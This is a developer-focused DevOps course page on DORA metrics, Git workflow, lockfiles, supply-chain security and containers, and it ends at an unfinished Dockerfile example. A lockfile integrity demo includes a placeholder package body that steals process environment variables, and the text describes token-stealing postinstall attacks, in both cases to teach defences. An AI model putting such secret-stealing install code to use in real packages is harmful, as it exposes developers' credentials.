<!--
Source: devops-course.html
Title: DevOps Course | TechToday
Description: A developer-centric DevOps course from Basic to Advanced covering DORA metrics, Git workflows, Docker, Kubernetes, CI/CD, Terraform, GitOps, zero-downtime migrations, OpenTelemetry, SLOs, and supply-chain security.
-->

<a id="devops-course"></a>

# DevOps

Updated on 30 Dec 2026

This course is written for the person who *writes the application*, not the person who administers the cluster. Start with **Basic** (Units 1–4) to master what you touch every week — reproducible builds, Dockerfiles, Compose, the Kubernetes objects developers write, CI pipelines, and `kubectl` debugging — then continue into **Advanced** (Units 5–9) for Linux and container internals, production Kubernetes, Terraform, GitOps, zero-downtime database migrations, OpenTelemetry, SLOs, and supply-chain security. Every mechanism worth seeing is an interactive animation: press **Play**, then step through it with the arrows.

> **Key idea**
>
> Four ideas carry almost all of DevOps for developers. **Small changes are safer than large ones** — every practice below shrinks the batch so mistakes are cheap to find and revert. **Everything is declared and reconciled** — you describe the desired state in Git, and a loop (Docker Compose, Kubernetes, Terraform, Argo CD) makes reality match it. **Artifacts are immutable and configuration is injected** — build once, promote the exact same digest across environments, and change only config. And **you cannot debug what you cannot see** — structured logs, metrics, and traces are part of the application, not an afterthought.

<a id="table-of-contents"></a>

## Table of Contents

**Basic**

1. [The Delivery Loop & DORA Metrics](#1-delivery-loop)
2. [Trunk-Based Development, PRs & Immutable Artifacts](#2-git-workflow)
3. [Reproducible Builds, Lockfiles & Supply-Chain Basics](#3-dependencies-lockfiles)
4. [What a Container Actually Is](#4-containers)
5. [Images, Layers & Writing a Clean Dockerfile](#5-images-dockerfile)
6. [Multi-Stage Builds, Build Secrets & Slim Images](#6-multi-stage-builds)
7. [Ports, Volumes & Docker Compose](#7-ports-volumes-compose)
8. [Signals, Graceful Shutdown & Debugging Containers](#8-docker-debugging)
9. [Kubernetes & the Reconciliation Loop](#9-k8s-reconcile)
10. [Pods, Deployments & Rolling Updates](#10-pods-deployments)
11. [Probes, Requests, Limits & OOMKilled](#11-probes-resources)
12. [ConfigMaps, Secrets, Services & Ingress](#12-k8s-config-networking)
13. [Continuous Integration — The Gate on `main`](#13-ci-pipelines)
14. [`kubectl` & Debugging Failing Pods](#14-kubectl-debugging)
15. [Observability Basics — Structured Logs, Metrics & Health](#15-observability-basics)
16. [Basic Recap](#16-basic-recap)

**Advanced**

17. [Linux Foundations for Developers](#17-linux-foundations)
18. [Container Internals: OverlayFS, Namespaces & cgroups v2](#18-container-internals)
19. [Registries, Tags, Content Digests & Multi-Arch Builds](#19-registries-digests)
20. [Local Microservices with Compose](#20-local-microservices)
21. [Hardening Production Containers](#21-production-containers)
22. [Kubernetes Control Plane & Pod Lifecycle](#22-k8s-architecture)
23. [Beyond Deployments: Jobs, CronJobs, StatefulSets & DaemonSets](#23-k8s-workloads)
24. [Kubernetes Networking, CoreDNS, kube-proxy & NetworkPolicies](#24-k8s-networking-deep)
25. [Storage, Scheduling, Affinity, Taints & PDBs](#25-k8s-storage-scheduling)
26. [Microservices in Kubernetes & Cascading Failures](#26-k8s-microservices)
27. [Autoscaling (HPA, VPA, KEDA) & Cost Awareness](#27-k8s-scaling)
28. [Helm, Kustomize & Manifest Management](#28-helm-kustomize)
29. [CI Pipeline Architecture & Test Strategy](#29-ci-architecture)
30. [Pipelines as Code: GitHub Actions in Depth](#30-github-actions-deep)
31. [Infrastructure as Code & Terraform for Developers](#31-iac-terraform)
32. [Deployment Strategies: Rolling, Blue-Green & Canary](#32-deploy-strategies)
33. [GitOps & Pull-Based Delivery](#33-gitops)
34. [Deploy Is Not Release: Feature Flags & Progressive Delivery](#34-feature-flags)
35. [Zero-Downtime Database Migrations](#35-zero-downtime-migrations)
36. [Production Configuration, Secrets & Rotation](#36-secrets-config)
37. [Observability I: Structured Logging & RED/USE Metrics](#37-logs-metrics)
38. [Observability II: Distributed Tracing & OpenTelemetry](#38-tracing-otel)
39. [SLIs, SLOs, Error Budgets & Burn-Rate Alerting](#39-slos-alerting)
40. [Incident Response, Runbooks & Blameless Postmortems](#40-incidents-postmortems)
41. [DevSecOps & Supply-Chain Security](#41-supply-chain-security)
42. [Case Study: Launching Express Delivery in the Checkout](#42-case-study)
43. [How to Approach Different Kinds of DevOps Problems](#43-how-to-approach)
44. [Mental Models & Visualisation Guide](#44-mental-models)
45. [Tips, Heuristics & Common Pitfalls](#45-tips-and-pitfalls)
46. [Cheat Sheet, Templates & Where to Go Next](#46-cheat-sheet)
---

<a id="basic"></a>

## Basic

The everyday DevOps, Docker, and Kubernetes skills an application developer uses every week — stop here and you can containerise, ship, deploy, and debug your own services with confidence.

<a id="unit-1"></a>

## Unit 1 — Flow, Git & Reproducible Builds

Why DevOps exists, how to measure delivery flow, and the two developer habits everything else rests on: short-lived branches and reproducible, immutable builds.

<a id="1-delivery-loop"></a>

## 1. The Delivery Loop & DORA Metrics

### Theory

- **Deploy frequency** `on demand` <!-- great -->
- **Change lead time** `hours, not weeks` <!-- great -->
- **Recovery time** `< 1 hour` <!-- great -->
- **Change fail rate** `low and stable` <!-- good -->
- **Rework rate** `most deploys are planned` <!-- good -->

DevOps began as an answer to a broken incentive structure, not a shopping list of tools. Traditionally, developers were rewarded for shipping features and operations engineers were rewarded for preventing outages. Because every change carries risk, the two teams fought over every release, producing six-week batches, manual checklists, and Friday deployment freezes. DevOps aligns both sides around one shared goal — *working software in front of users, continuously* — and treats delivery as a **closed loop** where production telemetry feeds directly into the next engineering decision.

> **Analogy** 🔬
>
> **Picture it — a laboratory running experiments**
>
> A lab that runs one massive experiment a year moves slowly because most hypotheses have flaws and you only learn by running them. A lab that runs small, reversible experiments every day learns ten times faster and breaks less. Elite software teams deploy frequently not because they are reckless, but because each change is small enough to verify automatically and roll back in seconds.

> **Interactive animation:** `feedback-loop` — rendered by the page script in the HTML version.

The five numbers in the strip above are the **DORA metrics** (DORA is the DevOps Research and Assessment programme). Older books list four; the current model has five, in two groups:

1. **Throughput — how many changes get through.** *Change lead time* (commit to production), *deployment frequency*, and *failed deployment recovery time* (how long until a bad deploy is repaired; older texts call it MTTR or "time to restore").
2. **Instability — how often a change goes wrong.** *Change fail rate* (share of deployments that need a rollback or hotfix) and *deployment rework rate* (share of deployments that were unplanned and only happened because of a production incident; added in 2024).

The key insight is that speed and stability usually move *together*: smaller batches have fewer interacting bugs, faster reviews, and easy rollbacks. Two warnings about old slides: the famous "elite / high / medium / low" table is gone (the 2025 report describes seven team profiles instead), and the metrics compare one service with its own past, not team A with team B.

> **Diagram:** `dora-five-deploys` — Five deploys, five numbers: how each DORA metric is counted. Deploys `d1`–`d5` (d2 failed and was repaired in 18 min, d3 was the unplanned hotfix) → throughput: median lead time 35 min, 5 deploys, recovery 18 min → instability: fail rate 1 of 5 = 20%, rework rate 1 of 5 = 20%.

**Code — the DORA metrics from a list of deploys**

```javascript
const deploys = [
  { id: "d1", leadMins: 35, failed: false, planned: true },
  { id: "d2", leadMins: 50, failed: true, planned: true, recoveryMins: 18 },
  { id: "d3", leadMins: 12, failed: false, planned: false },   // the hotfix for d2
  { id: "d4", leadMins: 40, failed: false, planned: true },
  { id: "d5", leadMins: 30, failed: false, planned: true },
];

const median = (xs) => [...xs].sort((a, b) => a - b)[Math.floor(xs.length / 2)];
const share = (f) => `${(deploys.filter(f).length / deploys.length) * 100}%`;

console.log("Median lead time:", median(deploys.map((d) => d.leadMins)), "min");   // Median lead time: 35 min
console.log("Change fail rate:", share((d) => d.failed));                          // Change fail rate: 20%
console.log("Rework rate:", share((d) => !d.planned));                             // Rework rate: 20%
console.log("Recovery time:", median(deploys.filter((d) => d.failed).map((d) => d.recoveryMins)), "min");
// Recovery time: 18 min
```

```python
deploys = [
    {"id": "d1", "lead_mins": 35, "failed": False},
    {"id": "d2", "lead_mins": 50, "failed": True, "restore_mins": 18},
    {"id": "d3", "lead_mins": 25, "failed": False},
    {"id": "d4", "lead_mins": 40, "failed": False},
    {"id": "d5", "lead_mins": 30, "failed": False},
]

lead_times = sorted(d["lead_mins"] for d in deploys)
median_lead = lead_times[len(lead_times) // 2]
cfr = sum(1 for d in deploys if d["failed"]) / len(deploys)
mttr = [d["restore_mins"] for d in deploys if d["failed"]][0]

print(f"Median lead time: {median_lead} min")    # Median lead time: 35 min
print(f"Change failure rate: {cfr:.0%}")         # Change failure rate: 20%
print(f"Time to restore: {mttr} min")            # Time to restore: 18 min
```

#### When to Use It & How to Approach Problems with It

1. **Asked to deploy daily?** First measure the lead time from commit to deploy. Safe automation comes before more speed.
2. **Deploys doubled but rework tripled?** Separate planned deploys from repair work. Delivery got less stable, not better.
3. **Releases come in big batches?** Make each change small enough to test automatically and roll back fast.
4. **Before you report one DORA number:** read it next to the others. Speed without stability hides problems.

- **Strength — outcomes, not vanity activity** You cannot improve lead time or recovery time by working harder or buying a dashboard; you have to fix a real bottleneck in testing, review, or rollout.
- **Weakness — silent on product value** Good DORA metrics show that your delivery machine is fast and safe, not that users want the feature you shipped. Pair them with product metrics.

> **Warning**
>
> **Never optimise deploy frequency in isolation.** Splitting one risky release into five empty deploys improves the number and nothing else. Always read the five DORA metrics together.

### Questions

1. Moving to daily deploys: where to start and what to refuse

Your team ships every two weeks in a four-hour manual maintenance window. Leadership asks you to "deploy daily". Where do you start, and what do you refuse to do first?

#### 1. Measure Commit-to-Deploy Lead Time **Safe automation comes first**

Refuse to simply run the same four-hour manual release every day — that multiplies risk without removing it. First, measure where time goes across the last ten releases (review wait, flaky CI, manual deploy steps, slow rollback). Fix **reversibility** first (fast, automated rollback), then automate the deploy itself, then shrink the batch size. Daily deploys are the *output* of safe automation, never the starting point.

```bash
# Commit time of every change that went out with v1.4.1 (compare with the deploy time)
git log --format='%h %cI' v1.4.0..v1.4.1
# a3f91c2 2026-12-08T09:00:00+00:00
# 7b20e4d 2026-12-08T08:15:00+00:00

# Deploy frequency: one tag per deploy, last five deploys
git tag --list 'deploy-2026-*' | tail -5
# deploy-2026-12-04
# deploy-2026-12-05
# deploy-2026-12-06
# deploy-2026-12-07
# deploy-2026-12-08
```

```python
from datetime import datetime, timezone

authored = datetime(2026, 12, 8, 9, 0, tzinfo=timezone.utc)
deployed = datetime(2026, 12, 8, 9, 42, tzinfo=timezone.utc)
lead_minutes = int((deployed - authored).total_seconds() // 60)
print(f"Commit lead time: {lead_minutes} minutes")   # Commit lead time: 42 minutes
```

2. Deploys doubled but rework tripled. What do you tell management?

After your team adopted AI coding assistants, deployment frequency doubled and lead time halved. In the same quarter the rework rate went from 8% to 25%. Management wants to celebrate. What do you tell them, and what do you change?

#### 1. Separate Planned from Repair Work **Less stable delivery**

1. **What the numbers say**: throughput went up and stability went down. One deploy in four now exists only to repair an earlier one, so a large part of the "doubled frequency" is repair work.
2. **Why it happens**: writing code became faster, but review, tests and rollout did not. More code reaches the same gates, and the gates let more mistakes through.
3. **What to change**: keep the changes small (assistants make very large pull requests easy), strengthen the automatic tests on the paths that failed, and put risky changes behind a canary ([topic 32](#32-deploy-strategies)) or a flag ([topic 34](#34-feature-flags)).
4. **What to report**: planned deploys per week next to the rework rate. If planned deploys did not rise, delivery did not get faster.

```javascript
const before = { deploysPerWeek: 20, reworkRate: 0.08 };
const after = { deploysPerWeek: 40, reworkRate: 0.25 };

const split = ({ deploysPerWeek, reworkRate }) => {
  const rework = deploysPerWeek * reworkRate;
  return { planned: Math.round(deploysPerWeek - rework), rework: Math.round(rework) };
};

console.log("before:", split(before));   // before: { planned: 18, rework: 2 }
console.log("after:", split(after));     // after: { planned: 30, rework: 10 }
// Real progress is 18 -> 30, not 20 -> 40, and repair work grew five times
```

> **Interactive animation:** `q-1-rework-split`

<a id="2-git-workflow"></a>

## 2. Trunk-Based Development, PRs & Immutable Artifacts

### Theory

- **Branch lifetime** `< 1–2 days` <!-- great -->
- **Build rule** `build once, promote digest` <!-- great -->
- **Source of truth** `main` <!-- good -->

Long-lived feature branches feel safe because your changes stay isolated from teammates — until merge day, when weeks of parallel edits collide in subtle semantic bugs that Git's textual merge never flags. **Trunk-based development** keeps `main` always releasable by merging small, focused pull requests every day (hiding unfinished user-facing work behind a feature flag when needed).

Once a commit lands on `main`, CI builds **one immutable artifact** — typically a container image identified by its SHA-256 content digest — and promotes that exact same artifact through dev, staging, and production. You never rebuild per environment; if you rebuild for production, you are shipping bytes you never tested in staging.

> **Analogy** 📦
>
> **Picture it — a sealed shipping crate**
>
> You pack and inspect the crate once at the factory, weld a tamper-proof seal onto it, and stamp its serial number on the manifest. At the warehouse (staging) and the storefront (production), you plug the same crate into local power (environment config) — you never unpack and re-assemble the goods at each stop.

> **Diagram:** `branch-age` — Merge pain grows with branch age: three weeks apart vs one day apart. Left: one feature branch collects 4 changes while `main` gets 4 others → merge day → conflicts. Right: three one-change branches, each merged into `main` the same day and tested by CI.

> **Interactive animation:** `branching` — rendered by the page script in the HTML version.

> **Diagram:** `one-digest-promoted` — One image digest goes to dev, staging and prod: only the config differs. Commit `9f4c2a1` → CI build (runs once) → image `sha256:7d3e…` → dev, staging, prod, each with its own injected config. A rebuild for prod would produce new, untested bytes.

> **Interactive animation:** `build-promote` — rendered by the page script in the HTML version.

```bash
# Build once and tag with the exact Git commit SHA (immutable identity)
SHA=$(git rev-parse --short HEAD)
echo "Building app:${SHA}"
# Building app:9f4c2a1

# Promote the exact same image digest from staging to prod — no rebuild
docker buildx imagetools create \
  --tag ghcr.io/acme/api:prod-2026-12-08 \
  ghcr.io/acme/api@sha256:7d3e9f8c1b2a4d5e6f708192a3b4c5d6e7f8091a2b3c4d5e6f708192a3b4c5d6
# Only a new name for the same digest is pushed; no layer is built or uploaded again
```

#### When to Use It & How to Approach Problems with It

1. **A branch older than a day or two?** Split the work into small pull requests and hide unfinished features behind a flag.
2. **A bug only in production, with an empty Git diff?** Check that staging and production run the same image digest.
3. **Critical fix, but `main` has new commits?** Stop the damage and fix forward on `main`. A release branch is the exception.
4. **Setting up a pipeline?** Build the image once and promote that digest. Then lock down how dependencies install: see [topic 3](#3-dependencies-lockfiles).

- **Strength — trivial bisect and rollback** When every PR is small and every build is immutable, reverting a bad deploy means pointing production at the previous digest and taking one clean `git revert`.
- **Weakness — requires discipline on incomplete work** Developers must learn to slice features vertically (backend API behind a flag, then UI) instead of parking a 4,000-line PR for three weeks.

> **Warning**
>
> **Never bake environment config (`API_URL`, database passwords, `NODE_ENV=staging`) into a build artifact.** Doing so forces you to rebuild per environment and destroys the guarantee that production runs what staging verified.

### Questions

1. A bug appears only in production, yet the Git diff is empty

Your CI pipeline currently builds a fresh Docker image on the `staging` branch and another fresh image when code merges to `prod`. A bug appears only in production even though the Git diff is empty. How could that happen?

#### 1. Build Once, Promote by Digest **Two builds, two artifacts**

Two separate builds at different times are not the same artifact. Between the staging build and the production build, a base image referenced by tag only (`python:3.14-slim`), an unlocked transitive dependency, or a system package (`apt-get upgrade`) changed upstream. The fix is to build once on `main`, record the immutable `sha256` digest, run tests against that digest, and deploy that exact digest to staging and production with only runtime environment variables changed.

```python
staging_build = {"commit": "9f4c2a1", "digest": "sha256:aaa111", "openssl": "3.0.13"}
prod_rebuild  = {"commit": "9f4c2a1", "digest": "sha256:bbb222", "openssl": "3.0.14"}

same_code = staging_build["commit"] == prod_rebuild["commit"]
same_bytes = staging_build["digest"] == prod_rebuild["digest"]

print("Same Git commit:", same_code)    # Same Git commit: True
print("Same tested bytes:", same_bytes) # Same tested bytes: False
```

2. Ship a critical fix when 14 new commits are already on `main`

Production runs commit `A`. Since then 14 more commits landed on `main`, two of them behind flags that are still off. A critical bug is found in production. Trunk-based development has no long-lived release branch, so how do you ship the fix?

#### 1. Stop the Damage, Fix Forward **Release branch only as exception**

1. **Stop the damage first**: turn the flag off, or roll back to the previous digest if the bug came with the last deploy. Often this ends the emergency.
2. **Default — fix forward**: write the fix on `main` with a test, let the pipeline run, and deploy `main` with all 14 commits. This is safe when `main` is really always releasable, which is what you pay the small PRs and the flags for.
3. **Exception — a short release branch**: if one of the 14 commits must not go out yet, create a branch from commit `A`, `git cherry-pick` the fix *from `main`*, build one new image, deploy it, and delete the branch.
4. **Fix on `main` first, always**. If the fix exists only on the release branch, the next normal deploy brings the bug back. That is the classic hotfix mistake.

```bash
# The fix is already merged to main as commit f13d42a
git switch -c hotfix/2026-12-08 9f4c2a1      # 9f4c2a1 = the commit that production runs
git cherry-pick -x f13d42a                   # -x records the original commit id in the message
git push origin hotfix/2026-12-08            # CI builds one image and records its digest

# After the deploy: the branch has done its job
git push origin --delete hotfix/2026-12-08
```

> **Interactive animation:** `q-2-hotfix-path`

<a id="3-dependencies-lockfiles"></a>

## 3. Reproducible Builds, Lockfiles & Supply-Chain Basics

### Theory

- **Pinning** `commit lockfiles` <!-- great -->
- **Install in CI** `npm ci` <!-- great -->
- **Base images** `pin minor + digest` <!-- good -->

"It works on my machine" is almost always a dependency drift problem. Manifest files (`package.json`, `pyproject.toml`, `requirements.txt`) express *ranges* like `^2.1.0` or `>=1.4`. When two developers or CI install from a range on different days, they get different transitive packages. A **lockfile** (`package-lock.json`, `uv.lock`, `poetry.lock`, `go.sum`) records the exact resolved version and cryptographic hash of every direct and transitive dependency so every machine installs the exact same dependency tree.

> **Diagram:** `lockfile-same-tree` — `^1.3.0` can install a different version each day; the lockfile installs one. Left, only `package.json`: Monday `1.3.0` → Thursday `1.3.1` → Friday `1.3.2`. Right, with `package-lock.json` and `npm ci`: `1.3.0` on every machine, hash checked.

> **Analogy** 🧾
>
> **Picture it — a recipe vs a dated grocery receipt**
>
> `package.json` is a recipe that says "add some sharp cheddar". `package-lock.json` is the exact grocery receipt listing the brand, batch number, and barcode of every ingredient you used when the dish actually worked.

> **Interactive animation:** `lockfile-install` — rendered by the page script in the HTML version.

```bash
# Bad in CI: updates dependencies and ignores lockfile mismatches
# npm install

# Good in CI: fails immediately if package.json and package-lock.json disagree
npm ci
# added 142 packages, and audited 143 packages in 3s
# found 0 vulnerabilities

# Python (uv) equivalent: fail if uv.lock does not match pyproject.toml
uv sync --locked
# Audited 28 packages in 42ms
# (--frozen also leaves the lockfile alone, but it does not check that it is up to date)
```

**Code — what the integrity field in a lockfile protects against**

```javascript
import { createHash } from "node:crypto";

// The same format as the "integrity" field in package-lock.json
const integrity = (bytes) => "sha512-" + createHash("sha512").update(bytes).digest("base64");

const published = Buffer.from("module.exports = () => 'hello'");
const lockfile = { "left-pad@1.3.0": integrity(published) };   // recorded when the PR was reviewed

const download = (bytes) =>
  integrity(bytes) === lockfile["left-pad@1.3.0"] ? "install" : "EINTEGRITY: refuse to install";

console.log(download(published));                                              // install
console.log(download(Buffer.from("module.exports = () => steal(process.env)")));   // EINTEGRITY: refuse to install
```

```python
import hashlib, json

# Lockfiles verify integrity by hashing downloaded artifacts
downloaded_bytes = b"requests==2.32.3 wheel payload"
expected_sha256 = hashlib.sha256(downloaded_bytes).hexdigest()
actual_sha256 = hashlib.sha256(downloaded_bytes).hexdigest()

print("Hash match:", actual_sha256 == expected_sha256)   # Hash match: True
print("Short hash:", actual_sha256[:12])                 # Short hash: 3168e8d8b113
```

#### When to Use It & How to Approach Problems with It

1. **Works on one machine, fails on another?** Commit the lockfile and install in CI with `npm ci`.
2. **`npm ci` fails on drift?** Update the lockfile on purpose with `npm install` and commit the change.
3. **A new patch release just came out?** Wait a few days and block install scripts. A lockfile alone does not stop a bad new version.
4. **Before you pin everything:** set up automated update pull requests, or known CVEs stay unpatched.

- **Strength — deterministic CI and safer upgrades** Builds stop breaking randomly on Monday morning because an upstream library published a patch release; upgrades happen in deliberate PRs.
- **Weakness — lockfiles grow stale without automation** Pinning everything forever leaves known CVEs unpatched. Pair lockfiles with automated weekly PRs (Dependabot or Renovate) that run your full test suite.

> **Warning**
>
> **Never add `package-lock.json`, `uv.lock`, or `go.sum` to `.gitignore` for applications.** Libraries leave ranges flexible for consumers, but deployable applications *must* commit their lockfiles.

#### Install-time attacks and the cool-down rule

A lockfile stops *silent* changes. It does not help when you update to a version that was malicious from the start. This happened several times on npm since September 2025: attackers took over maintainer accounts, published a new patch version of a popular package, and the package stole tokens from every machine that installed it. Most of these versions were found and removed within hours, which gives you four cheap defences:

1. **Wait before you upgrade (cool-down)**. Do not install versions that are only a few days old. npm has `min-release-age` (in days), pnpm has `minimumReleaseAge` (in minutes), Dependabot and Renovate have similar settings.
2. **Do not run install scripts by default**. A `postinstall` script runs with your user rights before you import anything. npm 12 blocks dependency scripts unless the project approves them; pnpm has done this since version 10.
3. **Do not install where secrets are**. Run the install step in a CI job that has no deploy keys and no publish token.
4. **Publish without a stored token**. If you publish packages, use trusted publishing (a short-lived identity from the CI run, [topic 30](#30-github-actions-deep)) instead of a long-lived npm token that a worm can steal.

> **Diagram:** `cooldown-window` — A 7-day cool-down never installs a version that was removed after hours. Day 0: malicious `1.3.1` is published and removed within hours. Without a cool-down: upgraded on day 0 → tokens stolen. With `min-release-age=7`: the version is too young → `1.3.0` stays → by day 7 `1.3.1` is gone.

```bash
# .npmrc in the repository: ignore versions younger than 7 days
npm config set min-release-age=7 --location=project

# npm 12: show dependencies that want to run install scripts, then approve only the ones you need
npm approve-scripts --allow-scripts-pending
npm approve-scripts esbuild
```

### Questions

1. Why does `npm ci` fail where `npm install` updates the lockfile?

Why does `npm ci` delete `node_modules` and fail if `package.json` doesn't match `package-lock.json`, whereas `npm install` silently updates the lockfile?

#### 1. Install Strictly from the Lockfile **Fails fast on drift**

`npm install` is a developer convenience for adding or resolving dependencies locally. In CI, silently mutating the lockfile means CI is no longer testing the exact dependency graph the developer committed — and a compromised or broken minor release can slip in unnoticed. `npm ci` enforces reproducibility by installing strictly from the lockfile hashes and failing fast if the manifest and lockfile have drifted.

```python
manifest = {"fastapi": ">=0.115.0", "pydantic": ">=2.9.0"}
lockfile = {"fastapi": "0.115.6", "pydantic": "2.10.3"}

missing = [pkg for pkg in manifest if pkg not in lockfile]
print("Unlocked packages:", missing)   # Unlocked packages: []
```

2. A patch update steals secrets. Which defences would have helped?

CI runs `npm ci`. On Tuesday Renovate opens a PR that updates a logging library from `4.1.2` to `4.1.3`; the tests are green and it is merged. On Wednesday it becomes known that `4.1.3` steals environment variables in a `postinstall` script. Which of these would have helped: the lockfile, `npm ci`, the integrity hash, a cool-down, blocked install scripts?

#### 1. Cool-Down and Blocked Install Scripts **Lockfile does not help**

1. **Lockfile, `npm ci`, integrity hash — no.** They guarantee that you install exactly what the PR recorded. The PR recorded the malicious version, so all three worked as designed.
2. **Cool-down of a few days — yes.** Renovate would not have proposed a version that was one day old, and the registry had removed it before the waiting time was over.
3. **Blocked install scripts — yes for this attack.** The payload never runs during the install. It would still run if the malicious code sat in the library itself and your app imported it.
4. **What to do now**: treat every machine that installed `4.1.3` as compromised, including the CI runner that tested the PR *before* the merge. Rotate every secret that was in its environment, then pin `4.1.2` and rebuild.

```javascript
const DAY = 24 * 60 * 60 * 1000;
const now = Date.parse("2026-12-08T10:00:00Z");
const releases = [
  { version: "4.1.3", published: "2026-12-07T21:00:00Z" },
  { version: "4.1.2", published: "2026-10-02T08:00:00Z" },
];

const allowed = (minDays) =>
  releases.find((r) => now - Date.parse(r.published) >= minDays * DAY)?.version;

console.log("no cool-down:", allowed(0));   // no cool-down: 4.1.3
console.log("7 days:", allowed(7));         // 7 days: 4.1.2
```

> **Interactive animation:** `q-3-bad-patch-defences`

<a id="unit-2"></a>

## Unit 2 — Docker for Developers

What a container actually is under the hood, how to write fast, slim Dockerfiles, and how to run and debug your app with its real dependencies locally.

<a id="4-containers"></a>

## 4. What a Container Actually Is

### Theory

- **Start time** `under a second` <!-- great -->
- **Kernel** `shared with host` <!-- ok -->
- **Sees** `namespaces` <!-- good -->
- **Uses** `cgroups` <!-- good -->

A container is not a lightweight virtual machine, and the distinction matters the very first time something breaks. A VM boots its own operating system kernel on virtualised hardware. A container is an **ordinary Linux process** running on the host kernel, wrapped in two kernel features: **namespaces** restrict what the process can *see* (its own process tree, filesystem root, hostname, and network stack), and **cgroups** cap what it can *consume* (CPU, memory, PIDs).

Because no kernel boots, containers start in milliseconds and carry only megabytes of overhead. On macOS or Windows, Docker Desktop runs a tiny hidden Linux VM so Linux containers have a Linux kernel to share.

> **Diagram:** `vm-vs-container` — A VM brings its own kernel, a container borrows the host's. Left: hardware → hypervisor → two guest kernels → apps. Right: hardware → one host kernel → namespaces + cgroups → processes.

> **Analogy** 🏨
>
> **Picture it — a hotel room, not a house**
>
> A virtual machine is a detached house with its own foundation, plumbing, and roof. A container is a hotel room: you get your own locked door, furniture, and room number, but you share the building's plumbing and foundation (the host kernel) with every other room on the floor.

> **Diagram:** `namespaces-vs-cgroups` — One process, two fences: namespaces limit what it sees, cgroups what it uses. Namespaces (pid, mnt, net, uts) → the `nginx` process ← cgroups (memory at most 256 MiB, cpu, pids), all enforced by the one host kernel.

> **Interactive animation:** `container-isolation` — rendered by the page script in the HTML version.

```bash
# Start nginx in the background
docker run -d --name web nginx:1.30-alpine
# 9a7f3c1e8b024f6a1c8d9e0b...

# Inside the container, nginx thinks it is PID 1
docker exec web ps -o pid,user,comm
# PID   USER     COMMAND
#     1 root     nginx
#    28 nginx    nginx

# Check the cgroup memory limit from inside a 256m container
docker run --rm --memory=256m alpine cat /sys/fs/cgroup/memory.max
# 268435456
```

#### When to Use It & How to Approach Problems with It

1. **Same code behaves differently on laptop and server?** Ship it as a container so both run the same files.
2. **Need strong isolation for untrusted code?** A container shares the host kernel. Consider a VM.
3. **Slow with a CPU limit on a big host?** Check how many workers the app starts. It may still see every core.
4. **Before you ship:** run as a non-root user. For what really builds the walls, see [topic 18](#18-container-internals).

- **Strength — ends environment drift** Your runtime, OS libraries, and app code ship as one immutable filesystem, so local dev, CI, and production execute identical bytes.
- **Weakness — process isolation is not VM security** By default UID 0 inside a container is UID 0 on the host, so a kernel bug or a careless volume mount can give an attacker root on the machine. Run as a non-root user, and see user namespaces in [topic 18](#18-container-internals).

> **Warning**
>
> **A Linux container image cannot run natively on a Windows kernel, and an `arm64` image (Apple Silicon) will not run natively on `amd64` servers.** Always verify target architecture (`linux/amd64` vs `linux/arm64`) before pushing to production.

### Questions

1. Why use Docker when VMs already exist and seem more secure?

A teammate asks: "Why use Docker when we already have VMs — aren't VMs more secure?" How do you answer?

#### 1. Packaging Versus Isolation **VMs isolate more strongly**

VMs *do* provide a stronger isolation boundary (a hypervisor plus separate kernels), which is why platforms that run untrusted code add a second wall: microVMs like Firecracker (a small VM per container) or gVisor (a user-space kernel that handles the system calls). As an application developer, though, you adopt containers for **packaging and speed**: a small artifact described by a code-reviewed `Dockerfile` that starts in under a second, so CI can bring up your service plus Postgres in seconds. In production, most teams get the best of both worlds by running containers *inside* cloud VMs.

```python
import os, platform

# Inside a Linux container, uname reports the host's kernel release
info = {
    "kernel_shared": True,
    "pid_inside_container": 1,
    "memory_limit_mib": 268435456 // (1024 * 1024),
}
print(info)   # {'kernel_shared': True, 'pid_inside_container': 1, 'memory_limit_mib': 256}
```

2. Node.js is very slow with `--cpus=1` on a 64-core server. Why?

You start a container with `--cpus=1` on a 64-core server. Inside it, your Node.js app creates one worker per CPU with `os.cpus().length` and becomes very slow. What happened?

#### 1. Know What the CPU Limit Hides **64 workers, 1 CPU**

1. **`--cpus=1` is a cgroup limit, not a namespace.** It limits how much CPU *time* the container gets. It does not hide the other cores: `/proc/cpuinfo` still shows all of them.
2. **So the app sees 64 cores and starts 64 workers**, which then share one core of CPU time. You pay for the memory of 64 processes and for constant switching between them, and the kernel stops the whole group whenever the quota is used up ([topic 18](#18-container-internals)).
3. **The fix is to set the number yourself**: pass the worker count as configuration, next to the CPU limit in the same file. Some runtimes read the cgroup limit (the JVM, Go since 1.25), others do not, so do not guess.

The measurement below was made on a 4-core machine with a limit of one CPU:

```bash
docker run --rm --cpus=1 node:26-alpine node -p 'require("os").cpus().length'
# 4
docker run --rm --cpus=1 python:3.14-slim python -c 'import os; print(os.cpu_count())'
# 4
```

```javascript
// Read the worker count from the environment; never derive it from the number of cores
const workers = (env) => {
  const n = Number(env.WEB_CONCURRENCY ?? 1);
  if (!Number.isInteger(n) || n < 1) throw new Error("WEB_CONCURRENCY must be a positive integer");
  return n;
};

console.log(workers({ WEB_CONCURRENCY: "2" }));   // 2
console.log(workers({}));                         // 1
```

> **Interactive animation:** `q-4-cpu-limit-workers`

<a id="5-images-dockerfile"></a>

## 5. Images, Layers & Writing a Clean Dockerfile

### Theory

- **Image** `read-only layer stack` <!-- great -->
- **Container** `image + thin writable layer` <!-- good -->
- **Cache rule** `order stable → volatile` <!-- great -->

An **image** is a stack of read-only filesystem layers. Each `COPY`, `ADD` or `RUN` instruction in your `Dockerfile` puts a new layer on top of the previous one; `ENV`, `CMD` or `USER` only change metadata. When you run a container, Docker mounts one thin **writable layer** on top. Deleting the container deletes that writable layer; the underlying image is untouched.

> **Diagram:** `shared-image-layers` — `docker rm` deletes one thin writable layer; the image below is untouched. Read-only image layers (`FROM` → `RUN pip install` → `COPY src/`) are shared by containers A and B → each container adds its own writable layer → removing A deletes only A's layer.

Understanding layer caching is the difference between a 4-second rebuild and a 4-minute rebuild. Docker caches each layer by its instruction and input file checksums. The moment one layer changes, **every layer after it is invalidated and rebuilt from scratch**. Therefore, always copy your dependency manifest (`package.json`, `requirements.txt`) and install packages *before* copying your application source code.

> **Analogy** 🍰
>
> **Picture it — a layer cake with a reusable base**
>
> You bake the sponge (base OS) and spread the jam (installed dependencies) once. When you change the lettering on top (your source code), you only redo the icing — unless you put the lettering *under* the jam, which forces you to re-bake from the bottom up.

> **Interactive animation:** `image-layers` — rendered by the page script in the HTML version.

> **Diagram:** `layer-order` — One changed line of source: the wrong order repeats the install, the right order does not. Left: `COPY . .` → `npm ci` runs again. Right: `COPY package*.json` → `npm ci` cached → only `COPY src/` runs.

```dockerfile
